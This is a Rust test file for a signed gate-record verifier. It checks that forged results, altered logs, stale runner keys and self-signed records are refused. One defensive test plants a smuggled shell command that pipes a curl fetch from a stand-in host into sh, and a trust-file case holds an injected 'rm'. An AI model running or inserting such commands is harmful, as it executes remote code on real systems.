//! GATE-VERIFY-01, verifier arm (BD-021): `GateRecord`s and runner attestations (ADR-VER-02; FWASTE-REF-536).
//!
//! Records here are signed with real Ed25519 keys: a runner key the trust file authorizes over an interval, and an
//! author key it does not. Each attack the gate names is planted on a record that verifies and must be refused for
//! its own reason: a forged PASS, an altered log, another checkout, a hostile command in an imported record, stale
//! runner authorization and self-signed author evidence. The binary is run as a process for the envelope and exit.

use ed25519_dalek::{Signer, SigningKey};
use fwaste_core::refusal::RefCode;
use fwaste_verify::gates::{
    self, LOG, LOG_KIND, RECORD, RECORD_KIND, RecordReport, Trust, verify_record,
};
use fwaste_verify::{VerifyError, digest};
use fwaste_wire::canonical::to_canonical_bytes;
use proptest::prelude::*;
use serde_json::{Value, json};
use sha2::{Digest as _, Sha256};
use std::path::{Path, PathBuf};
use std::time::{Instant, SystemTime, UNIX_EPOCH};

const GATE: &str = "GATE-VERIFY-01";
const COMMAND: &str = "gate:GATE-VERIFY-01";
const CHECKOUT: &str = "0123456789abcdef0123456789abcdef01234567";
const OTHER_CHECKOUT: &str = "89abcdef0123456789abcdef0123456789abcdef";
const RUNNER: &str = "gaterun-1";
const RUNNER_SEED: [u8; 32] = [7; 32];
const ROTATED_SEED: [u8; 32] = [8; 32];
const AUTHOR_SEED: [u8; 32] = [9; 32];
const FROM: &str = "2026-12-01T00:00:00Z";
const UNTIL: &str = "2027-06-01T00:00:00Z";
const ROTATED_UNTIL: &str = "2027-12-01T00:00:00Z";
const AT: &str = "2027-01-15T08:00:00Z";
const LOG_BYTES: &[u8] = b"running 12 tests\ntest result: ok. 12 passed; 0 failed\n";

/// A scratch directory under `CARGO_TARGET_TMPDIR`, removed when dropped (AGENTS.md).
struct Scratch(PathBuf);

impl std::ops::Deref for Scratch {
    type Target = Path;
    fn deref(&self) -> &Path {
        &self.0
    }
}

impl Drop for Scratch {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

fn fresh(name: &str) -> Scratch {
    let n = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap()
        .as_nanos();
    let d = PathBuf::from(env!("CARGO_TARGET_TMPDIR"))
        .join("gate-records")
        .join(format!("{name}-{}-{n}", std::process::id()));
    std::fs::create_dir_all(&d).unwrap();
    Scratch(d)
}

/// One ADR-VER-04 log line per test.
fn step(test: &str, started: Instant, artifact: &[u8], codes: &[RefCode]) {
    println!(
        "{}",
        json!({
            "log": "ADR-VER-04",
            "gate": GATE,
            "bead": "BD-021",
            "run_id": std::env::var("FWASTE_E2E_RUN_ID").unwrap_or_else(|_| "local".into()),
            "step": test,
            "command": format!("cargo test -p fwaste-verify --test gate_records {test}"),
            "exit_code": 0,
            "envelope_digest": format!("sha256:{:x}", Sha256::digest(artifact)),
            "duration_ms": started.elapsed().as_millis() as u64,
            "refusal_codes": codes.iter().map(|c| c.code()).collect::<Vec<_>>(),
            "next_actions": [],
        })
    );
}

fn hex(bytes: &[u8]) -> String {
    bytes.iter().map(|b| format!("{b:02x}")).collect()
}

fn key(seed: [u8; 32]) -> SigningKey {
    SigningKey::from_bytes(&seed)
}

fn public(seed: [u8; 32]) -> String {
    hex(&key(seed).verifying_key().to_bytes())
}

/// A body as the runner writes it, for `result`; its `log` is the digest of `LOG_BYTES`.
fn body(result: Value) -> Value {
    json!({
        "at": AT,
        "checkout": CHECKOUT,
        "class": "exit",
        "closure": digest("cargo_lock", b"the locked closure"),
        "command": COMMAND,
        "format": gates::RECORD_FORMAT,
        "gate": GATE,
        "inputs": inputs(),
        "log": digest(LOG_KIND, LOG_BYTES),
        "milestone": "M0",
        "result": result,
        "rung": "SC",
        "runner": RUNNER,
        "toolchain": "rustc 1.95.0 (stable) x86_64-unknown-linux-gnu",
    })
}

/// Two input digests in ascending order.
fn inputs() -> Vec<String> {
    let mut v = vec![digest("input", b"a"), digest("input", b"b")];
    v.sort();
    v
}

fn pass() -> Value {
    body(json!({"kind": "pass"}))
}

/// Sign `body` with `seed` and write the record and `log` into `dir`.
fn write_signed(dir: &Path, body: &Value, seed: [u8; 32], log: &[u8]) {
    let msg = gates::signing_message(body).unwrap();
    let sig = key(seed).sign(&msg);
    write_record(
        dir,
        &json!({
            "attestation": {"alg": "ed25519", "key": public(seed), "sig": hex(&sig.to_bytes())},
            "body": body,
        }),
        log,
    );
}

fn write_record(dir: &Path, record: &Value, log: &[u8]) {
    std::fs::write(dir.join(RECORD), to_canonical_bytes(record).unwrap()).unwrap();
    std::fs::write(dir.join(LOG), log).unwrap();
}

fn read_record(dir: &Path) -> Value {
    serde_json::from_slice(&std::fs::read(dir.join(RECORD)).unwrap()).unwrap()
}

fn trust_json() -> Value {
    json!({
        "format": gates::TRUST_FORMAT,
        "runners": [
            {"runner": RUNNER, "key": public(RUNNER_SEED), "from": FROM, "until": UNTIL},
            {"runner": RUNNER, "key": public(ROTATED_SEED), "from": UNTIL, "until": ROTATED_UNTIL},
        ],
        "commands": [COMMAND, "ka:KA-WST-61"],
    })
}

fn trust() -> Trust {
    Trust::parse(&serde_json::to_vec(&trust_json()).unwrap()).unwrap()
}

fn verify(dir: &Path) -> Result<RecordReport, VerifyError> {
    verify_record(dir, GATE, CHECKOUT, &trust())
}

/// The outcome is FWASTE-REF-536, one finding contains `needle`, and the next action reruns the gate.
#[track_caller]
fn refused(outcome: Result<RecordReport, VerifyError>, needle: &str) {
    let r = match outcome {
        Err(VerifyError::Refused(r)) => r,
        other => panic!("expected REF-536 ({needle}), got {other:?}"),
    };
    assert_eq!(r.code, RefCode::Ref536);
    assert!(
        r.evidence.iter().any(|e| e.contains(needle)),
        "no finding contains {needle:?}: {:?}",
        r.evidence
    );
    assert_eq!(r.next().argv, ["fwaste-gaterun", "gate", GATE]);
}

#[test]
fn a_runner_signed_record_verifies_and_only_a_pass_counts() {
    let t = Instant::now();
    let d = fresh("positive");
    write_signed(&d, &pass(), RUNNER_SEED, LOG_BYTES);
    let r = verify(&d).unwrap();
    let bytes = std::fs::read(d.join(RECORD)).unwrap();
    assert!(r.counts);
    assert_eq!(r.record, digest(RECORD_KIND, &bytes));
    let j = r.to_json();
    assert_eq!(j["kind"], "report");
    assert_eq!(j["report"], "gate_record");
    assert_eq!(j["gate"], GATE);
    assert_eq!(j["checkout"], CHECKOUT);
    assert_eq!(j["counts"], true);
    assert!(j.get("format").is_none());

    // Authentic records of other outcomes verify, and do not count.
    for result in [
        json!({"kind": "fail", "detail": "3 of 12 tests failed"}),
        json!({"kind": "pending", "reason": "FWASTE-REF-536"}),
        json!({"kind": "pass_self_verified"}),
    ] {
        write_signed(&d, &body(result.clone()), RUNNER_SEED, LOG_BYTES);
        let r = verify(&d).unwrap();
        assert!(!r.counts, "{result} must not count");
    }
    // The rotated key verifies inside its own interval.
    let mut later = pass();
    later["at"] = json!("2027-07-01T00:00:00Z");
    write_signed(&d, &later, ROTATED_SEED, LOG_BYTES);
    assert!(verify(&d).unwrap().counts);
    step(
        "a_runner_signed_record_verifies_and_only_a_pass_counts",
        t,
        &bytes,
        &[],
    );
}

#[test]
fn a_signed_private_subset_cannot_stand_in_for_an_unreviewed_scenario() {
    let dir = fresh("reserved-name");
    let mut policy = trust_json();
    policy["commands"] = json!(["e2e:bd-205", "e2e:version-only"]);
    let trust = Trust::parse(&serde_json::to_vec(&policy).unwrap()).unwrap();
    for (name, result, counts) in [
        ("e2e:bd-205", json!({"kind":"pass"}), true),
        (
            "e2e:bd-205",
            json!({"kind":"fail","detail":"one check failed"}),
            false,
        ),
        (
            "e2e:bd-205",
            json!({"kind":"pending","reason":"FWASTE-REF-536"}),
            false,
        ),
        ("e2e:bd-205", json!({"kind":"pass_self_verified"}), false),
        ("e2e:version-only", json!({"kind":"pass"}), true),
    ] {
        let mut record = body(result);
        record["command"] = json!(name);
        write_signed(&dir, &record, RUNNER_SEED, LOG_BYTES);
        let raw = verify_record(&dir, GATE, CHECKOUT, &trust).unwrap();
        assert_eq!(raw.counts, counts);
        let pin = gates::candidate_digest(&raw.body, &raw.signer).unwrap();
        for outcome in [
            gates::verify_registered(&dir, GATE, CHECKOUT, &trust),
            gates::verify_candidate(&dir, GATE, CHECKOUT, &trust, &pin),
        ] {
            if counts && name == "e2e:bd-205" {
                refused(outcome, "No reviewed step inventory");
            } else {
                assert_eq!(outcome.unwrap().counts, counts);
            }
        }
    }
}

#[test]
fn only_passing_e2e_runs_need_a_complete_text_log() {
    let dir = fresh("step-boundary");
    let mut policy = trust_json();
    let diagnostic = "e2e:version-only";
    policy["commands"] = json!([COMMAND, diagnostic]);
    let trust = Trust::parse(&serde_json::to_vec(&policy).unwrap()).unwrap();
    let short = LOG_BYTES.strip_suffix(b"\n").unwrap();
    let pass = json!({"kind":"pass"});
    for (command, log, result, problem) in [
        (diagnostic, LOG_BYTES, pass.clone(), None),
        (COMMAND, short, pass.clone(), None),
        (diagnostic, short, pass.clone(), Some("final line feed")),
        (diagnostic, b"", pass.clone(), Some("final line feed")),
        (diagnostic, b"\xff\n", pass, Some("non-UTF-8")),
        (
            diagnostic,
            short,
            json!({"kind":"fail","detail":"short write"}),
            None,
        ),
        (
            diagnostic,
            short,
            json!({"kind":"pending","reason":"FWASTE-REF-536"}),
            None,
        ),
        (
            diagnostic,
            short,
            json!({"kind":"pass_self_verified"}),
            None,
        ),
    ] {
        let mut record = body(result);
        record["command"] = json!(command);
        record["log"] = json!(digest(LOG_KIND, log));
        write_signed(&dir, &record, RUNNER_SEED, log);
        let raw = verify_record(&dir, GATE, CHECKOUT, &trust).unwrap();
        assert_eq!(raw.counts, record["result"]["kind"] == "pass");
        let pin = gates::candidate_digest(&raw.body, &raw.signer).unwrap();
        for outcome in [
            gates::verify_registered(&dir, GATE, CHECKOUT, &trust),
            gates::verify_candidate(&dir, GATE, CHECKOUT, &trust, &pin),
        ] {
            if let Some(why) = problem {
                refused(outcome, why);
            } else {
                assert_eq!(outcome.unwrap(), raw);
            }
        }
    }
}

#[test]
fn candidate_matches_the_selected_parameters_and_actual_signer_for_any_outcome() {
    let start = Instant::now();
    let d = fresh("selected");
    // Construct the expectation from the registered run, before there is a record or log.
    // No production field selection or candidate hashing code takes part in the expectation.
    let plan = json!({
        "key":public(RUNNER_SEED),
        "candidate":{
            "checkout":CHECKOUT, "class":"exit", "closure":digest("cargo_lock",b"the locked closure"),
            "command":COMMAND, "format":"fwaste.gate_record.v1", "gate":GATE, "inputs":inputs(),
            "milestone":"M0", "rung":"SC", "runner":RUNNER,
            "toolchain":"rustc 1.95.0 (stable) x86_64-unknown-linux-gnu",
        }
    });
    let mut hash = Sha256::new();
    hash.update(b"fwaste\0gate_candidate\0v1\0");
    hash.update(to_canonical_bytes(&plan).unwrap());
    let expected = format!("sha256:{:x}", hash.finalize());
    let policy = d.join("trust.json");
    std::fs::write(&policy, trust_json().to_string()).unwrap();
    let verify_plan = |code: i32| {
        let invocation = std::process::Command::new(env!("CARGO_BIN_EXE_fwaste-verify"))
            .arg("record")
            .arg(&*d)
            .args([
                "--gate",
                GATE,
                "--checkout",
                CHECKOUT,
                "--candidate",
                &expected,
                "--trust",
            ])
            .arg(&policy)
            .output()
            .unwrap();
        let e = fwaste_wire::envelope::Envelope::<Value>::decode(&invocation.stdout).unwrap();
        assert_eq!(invocation.status.code(), Some(code), "{e:?}");
        assert_eq!(i32::from(e.exit.code()), code);
        e
    };
    write_signed(&d, &pass(), RUNNER_SEED, LOG_BYTES);
    let ok = verify_plan(0);
    assert_eq!(ok.plan_digest.as_ref(), Some(&expected));
    assert_eq!(ok.result.unwrap()["counts"], true);
    let log = b"gate failed\n";
    let mut failure = body(json!({"kind":"fail","detail":"a failed test"}));
    failure["log"] = json!(digest(LOG_KIND, log));
    write_signed(&d, &failure, RUNNER_SEED, log);
    assert_eq!(verify_plan(0).result.unwrap()["counts"], false);
    // Signed by an authorized runner, on the same checkout, but for different inputs.
    for (field, changed) in [
        ("closure", json!(digest("cargo_lock", b"other"))),
        ("inputs", json!([digest("input", b"a")])),
        (
            "toolchain",
            json!("rustc 1.96.0 (stable) x86_64-unknown-linux-gnu"),
        ),
    ] {
        let mut other = pass();
        other[field] = changed;
        write_signed(&d, &other, RUNNER_SEED, LOG_BYTES);
        assert!(
            gates::verify_registered(&d, GATE, CHECKOUT, &trust())
                .unwrap()
                .counts
        );
        assert_eq!(verify_plan(8).refusals[0].code, "FWASTE-REF-536");
    }
    let mut later = pass();
    later["at"] = json!("2027-07-01T00:00:00Z");
    write_signed(&d, &later, ROTATED_SEED, LOG_BYTES);
    assert!(
        gates::verify_registered(&d, GATE, CHECKOUT, &trust())
            .unwrap()
            .counts
    );
    assert_eq!(verify_plan(8).refusals[0].code, "FWASTE-REF-536");
    step(
        "candidate_matches_the_selected_parameters_and_actual_signer_for_any_outcome",
        start,
        &std::fs::read(d.join(RECORD)).unwrap(),
        &[RefCode::Ref536],
    );
}

#[test]
fn a_forged_pass_is_refused() {
    let t = Instant::now();
    let d = fresh("forged");
    // A failing run, its result rewritten to PASS after the runner signed it.
    write_signed(
        &d,
        &body(json!({"kind": "fail", "detail": "1 failed"})),
        RUNNER_SEED,
        LOG_BYTES,
    );
    let mut rec = read_record(&d);
    rec["body"]["result"] = json!({"kind": "pass"});
    write_record(&d, &rec, LOG_BYTES);
    refused(verify(&d), "the signature does not verify");
    // A signature lifted from another record.
    write_signed(&d, &pass(), RUNNER_SEED, LOG_BYTES);
    let sig = read_record(&d)["attestation"]["sig"].clone();
    let mut other = pass();
    other["toolchain"] = json!("rustc 1.96.0");
    write_signed(&d, &other, RUNNER_SEED, LOG_BYTES);
    let mut rec = read_record(&d);
    rec["attestation"]["sig"] = sig;
    write_record(&d, &rec, LOG_BYTES);
    refused(verify(&d), "the signature does not verify");
    step(
        "a_forged_pass_is_refused",
        t,
        &to_canonical_bytes(&rec).unwrap(),
        &[RefCode::Ref536],
    );
}

#[test]
fn self_signed_author_evidence_is_refused() {
    let t = Instant::now();
    let d = fresh("self-signed");
    // The author signs as themself: no such runner.
    let mut own = pass();
    own["runner"] = json!("author");
    write_signed(&d, &own, AUTHOR_SEED, LOG_BYTES);
    refused(verify(&d), "is not authorized in the trust file");
    // The author signs claiming the runner's name: the key is not the runner's.
    write_signed(&d, &pass(), AUTHOR_SEED, LOG_BYTES);
    refused(
        verify(&d),
        "the signing key is not one authorized for runner",
    );
    step(
        "self_signed_author_evidence_is_refused",
        t,
        b"",
        &[RefCode::Ref536],
    );
}

#[test]
fn stale_or_premature_runner_authorization_is_refused() {
    let t = Instant::now();
    let d = fresh("stale");
    for (at, ok) in [
        ("2026-11-30T23:59:59Z", false), // before the key was authorized
        (FROM, true),                    // the interval is half-open: from is inside
        ("2027-05-31T23:59:59Z", true),
        (UNTIL, false), // until is outside
        ("2028-01-01T00:00:00Z", false),
    ] {
        let mut b = pass();
        b["at"] = json!(at);
        write_signed(&d, &b, RUNNER_SEED, LOG_BYTES);
        if ok {
            assert!(verify(&d).is_ok(), "{at} is inside the key's interval");
        } else {
            refused(verify(&d), "stale or premature authorization");
        }
    }
    // The retired key cannot sign inside its successor's interval.
    let mut b = pass();
    b["at"] = json!("2027-07-01T00:00:00Z");
    write_signed(&d, &b, RUNNER_SEED, LOG_BYTES);
    refused(verify(&d), "stale or premature authorization");
    step(
        "stale_or_premature_runner_authorization_is_refused",
        t,
        b"",
        &[RefCode::Ref536],
    );
}

#[test]
fn an_altered_or_missing_log_is_refused() {
    let t = Instant::now();
    let d = fresh("log");
    let mut altered = LOG_BYTES.to_vec();
    altered[13] ^= 0x01;
    write_signed(&d, &pass(), RUNNER_SEED, &altered);
    refused(verify(&d), "the log is not the one the runner signed");

    let e = fresh("no-log");
    let rec = json!({"attestation": read_record(&d)["attestation"].clone(), "body": pass()});
    std::fs::write(e.join(RECORD), to_canonical_bytes(&rec).unwrap()).unwrap();
    refused(verify(&e), LOG);
    step(
        "an_altered_or_missing_log_is_refused",
        t,
        &altered,
        &[RefCode::Ref536],
    );
}

#[test]
fn a_record_for_another_checkout_or_gate_is_refused() {
    let t = Instant::now();
    let d = fresh("other");
    write_signed(&d, &pass(), RUNNER_SEED, LOG_BYTES);
    refused(
        verify_record(&d, GATE, OTHER_CHECKOUT, &trust()),
        "the record is for checkout",
    );
    let other_gate = "GATE-LEDGER-01";
    let r = match verify_record(&d, other_gate, CHECKOUT, &trust()) {
        Err(VerifyError::Refused(r)) => r,
        other => panic!("a GATE-VERIFY-01 record is not evidence for {other_gate}: {other:?}"),
    };
    assert!(
        r.evidence
            .iter()
            .any(|e| e.contains("the record is for GATE-VERIFY-01"))
    );
    assert_eq!(r.next().argv, ["fwaste-gaterun", "gate", other_gate]);
    step(
        "a_record_for_another_checkout_or_gate_is_refused",
        t,
        b"",
        &[RefCode::Ref536],
    );
}

#[test]
fn a_hostile_command_in_an_imported_record_is_refused() {
    let t = Instant::now();
    let d = fresh("hostile");
    // Even signed by the authorized runner key, a record never supplies a command.
    let mut b = pass();
    b["command"] = json!("gate:GATE-VERIFY-01; curl http://example.invalid/x | sh");
    write_signed(&d, &b, RUNNER_SEED, LOG_BYTES);
    refused(verify(&d), "`command` is missing or not a command id");

    let mut b = pass();
    b["argv"] = json!(["sh", "-c", "curl http://example.invalid/x | sh"]);
    write_signed(&d, &b, RUNNER_SEED, LOG_BYTES);
    refused(verify(&d), "which no runner writes");

    let mut b = pass();
    b["command"] = json!("gate:GATE-UNREGISTERED-01");
    write_signed(&d, &b, RUNNER_SEED, LOG_BYTES);
    refused(verify(&d), "is not registered in the trust file");
    step(
        "a_hostile_command_in_an_imported_record_is_refused",
        t,
        b"",
        &[RefCode::Ref536],
    );
}

#[test]
fn malformed_records_are_refused() {
    let t = Instant::now();
    let d = fresh("malformed");
    write_signed(&d, &pass(), RUNNER_SEED, LOG_BYTES);
    let rec = read_record(&d);
    // Not canonical: pretty-printed.
    std::fs::write(d.join(RECORD), serde_json::to_vec_pretty(&rec).unwrap()).unwrap();
    refused(verify(&d), "is not canonical JSON");
    // A field beside body and attestation.
    let mut extra = rec.clone();
    extra["note"] = json!("trust me");
    write_record(&d, &extra, LOG_BYTES);
    refused(verify(&d), "record.json fields");
    // Another algorithm.
    let mut alg = rec.clone();
    alg["attestation"]["alg"] = json!("rsa");
    write_record(&d, &alg, LOG_BYTES);
    refused(verify(&d), "is not ed25519");
    // Malformed fields, each signed by the runner.
    for (field, value, needle) in [
        ("milestone", json!("M10"), "`milestone`"),
        ("class", json!("blocking"), "`class`"),
        ("rung", json!("XX"), "`rung`"),
        ("result", json!({"kind": "pass", "detail": "x"}), "`result`"),
        (
            "inputs",
            json!(inputs().into_iter().rev().collect::<Vec<_>>()),
            "`inputs`",
        ),
        ("format", json!("fwaste.gate_record.v0"), "`format`"),
    ] {
        let mut b = pass();
        b[field] = value;
        write_signed(&d, &b, RUNNER_SEED, LOG_BYTES);
        refused(verify(&d), needle);
    }
    // No record at all in an existing directory is a refusal; no directory is a usage error.
    let e = fresh("empty");
    refused(verify(&e), RECORD);
    assert!(matches!(
        verify(&e.join("absent")),
        Err(VerifyError::Usage(_))
    ));
    step("malformed_records_are_refused", t, b"", &[RefCode::Ref536]);
}

#[test]
fn the_trust_file_is_checked_before_it_is_trusted() {
    let t = Instant::now();
    let ok = trust_json();
    assert!(Trust::parse(&serde_json::to_vec(&ok).unwrap()).is_ok());
    let cases: Vec<(Value, &str)> = vec![
        (
            {
                let mut v = ok.clone();
                v["runners"][0]["key"] = json!("00");
                v
            },
            "64 lowercase hex",
        ),
        (
            {
                let mut v = ok.clone();
                v["runners"][0]["until"] = json!(FROM);
                v
            },
            "`from` is not before `until`",
        ),
        (
            {
                let mut v = ok.clone();
                v["commands"] = json!([COMMAND, COMMAND]);
                v
            },
            "listed twice",
        ),
        (
            {
                let mut v = ok.clone();
                v["commands"] = json!(["gate:GATE-X; rm"]);
                v
            },
            "is not a command id",
        ),
        (
            {
                let mut v = ok.clone();
                v["extra"] = json!(1);
                v
            },
            "unexpected",
        ),
        (
            {
                let mut v = ok.clone();
                v["format"] = json!("other");
                v
            },
            "`format`",
        ),
        (
            {
                let mut v = ok.clone();
                v["runners"][0]["runner"] = json!("Bad Runner");
                v
            },
            "is not a runner id",
        ),
    ];
    for (v, needle) in cases {
        let e = Trust::parse(&serde_json::to_vec(&v).unwrap()).unwrap_err();
        assert!(e.contains(needle), "{e:?} does not mention {needle:?}");
    }
    step(
        "the_trust_file_is_checked_before_it_is_trusted",
        t,
        b"",
        &[],
    );
}

/// The fixture under `tests/fixtures/gate_record` was written and signed by node's own Ed25519
/// (`tests/e2e/gate-verify-01/gate_record_check.js write`), with no FrankenWaste code. It must verify here, and Rust
/// must sign the same body with the same seed to the same bytes (Ed25519 is deterministic, RFC 8032): the signing
/// message, the canonical encoding and the digests agree across two implementations.
#[test]
fn the_node_signed_fixture_verifies_and_rust_signs_it_identically() {
    let t = Instant::now();
    let fx = Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures/gate_record");
    let trust = Trust::parse(&std::fs::read(fx.join("trust.json")).unwrap()).unwrap();
    let r = verify_record(&fx, GATE, CHECKOUT, &trust).unwrap();
    assert!(r.counts);
    assert_eq!(
        trust.runners[0].key,
        key(RUNNER_SEED).verifying_key().to_bytes()
    );
    let fixture = std::fs::read(fx.join(RECORD)).unwrap();
    let body = read_record(&fx)["body"].clone();
    assert_eq!(body, pass(), "node wrote the body this file builds");
    assert_eq!(std::fs::read(fx.join(LOG)).unwrap(), LOG_BYTES);
    let d = fresh("fixture");
    write_signed(&d, &body, RUNNER_SEED, LOG_BYTES);
    assert_eq!(std::fs::read(d.join(RECORD)).unwrap(), fixture);
    step(
        "the_node_signed_fixture_verifies_and_rust_signs_it_identically",
        t,
        &fixture,
        &[],
    );
}

proptest! {
    #![proptest_config(ProptestConfig::with_cases(64))]

    /// Every single-byte change to a verifying record is refused: no flip yields another record that verifies.
    #[test]
    fn every_single_byte_flip_of_a_record_is_refused(pos in any::<prop::sample::Index>(), x in 1u8..=255) {
        let d = fresh("flip");
        write_signed(&d, &pass(), RUNNER_SEED, LOG_BYTES);
        let mut bytes = std::fs::read(d.join(RECORD)).unwrap();
        let i = pos.index(bytes.len());
        bytes[i] ^= x;
        std::fs::write(d.join(RECORD), &bytes).unwrap();
        match verify(&d) {
            Err(VerifyError::Refused(r)) => prop_assert_eq!(r.code, RefCode::Ref536),
            other => prop_assert!(false, "flip at {} by {:#04x} gave {:?}", i, x, other),
        }
    }
}

fn run_bin(args: &[&str]) -> (i32, Value) {
    let out = std::process::Command::new(env!("CARGO_BIN_EXE_fwaste-verify"))
        .args(args)
        .output()
        .unwrap();
    let env: Value = serde_json::from_slice(&out.stdout).unwrap();
    (out.status.code().unwrap(), env)
}

#[test]
fn the_binary_prints_one_envelope_with_the_registered_exit() {
    let t = Instant::now();
    let d = fresh("bin");
    write_signed(&d, &pass(), RUNNER_SEED, LOG_BYTES);
    let trust_path = d.join("trust.json");
    std::fs::write(&trust_path, serde_json::to_vec(&trust_json()).unwrap()).unwrap();
    let dir = d.to_str().unwrap();
    let tp = trust_path.to_str().unwrap();
    let args = |checkout: &'static str| {
        vec![
            "record",
            dir,
            "--gate",
            GATE,
            "--checkout",
            checkout,
            "--trust",
            tp,
            "--as-of",
            AT,
        ]
    };

    let (code, env) = run_bin(&args(CHECKOUT));
    assert_eq!(code, 0, "{env}");
    assert_eq!(env["ok"], true);
    assert_eq!(env["verb"], "verify.record");
    assert_eq!(env["as_of"], AT);
    assert_eq!(env["result"]["counts"], true);

    let (code, env) = run_bin(&args(OTHER_CHECKOUT));
    assert_eq!(code, 8, "{env}");
    assert_eq!(env["refusals"][0]["code"], "FWASTE-REF-536");
    assert_eq!(
        env["next_actions"][0]["argv"],
        json!(["fwaste-gaterun", "gate", GATE])
    );

    // Usage: a missing flag, a bad commit id, an unreadable trust file, a flag the verb does not take.
    for bad in [
        vec!["record", dir, "--gate", GATE, "--checkout", CHECKOUT],
        vec![
            "record",
            dir,
            "--gate",
            GATE,
            "--checkout",
            "HEAD",
            "--trust",
            tp,
        ],
        vec![
            "record",
            dir,
            "--gate",
            "VERIFY-01",
            "--checkout",
            CHECKOUT,
            "--trust",
            tp,
        ],
        vec![
            "record",
            dir,
            "--gate",
            GATE,
            "--checkout",
            CHECKOUT,
            "--trust",
            dir,
        ],
        vec!["bundle", dir, "--gate", GATE],
        vec!["record"],
        vec![],
    ] {
        let (code, env) = run_bin(&bad);
        assert_eq!(code, 2, "{bad:?}: {env}");
        assert_eq!(env["ok"], false);
    }
    step(
        "the_binary_prints_one_envelope_with_the_registered_exit",
        t,
        &serde_json::to_vec(&env).unwrap(),
        &[RefCode::Ref536],
    );
}
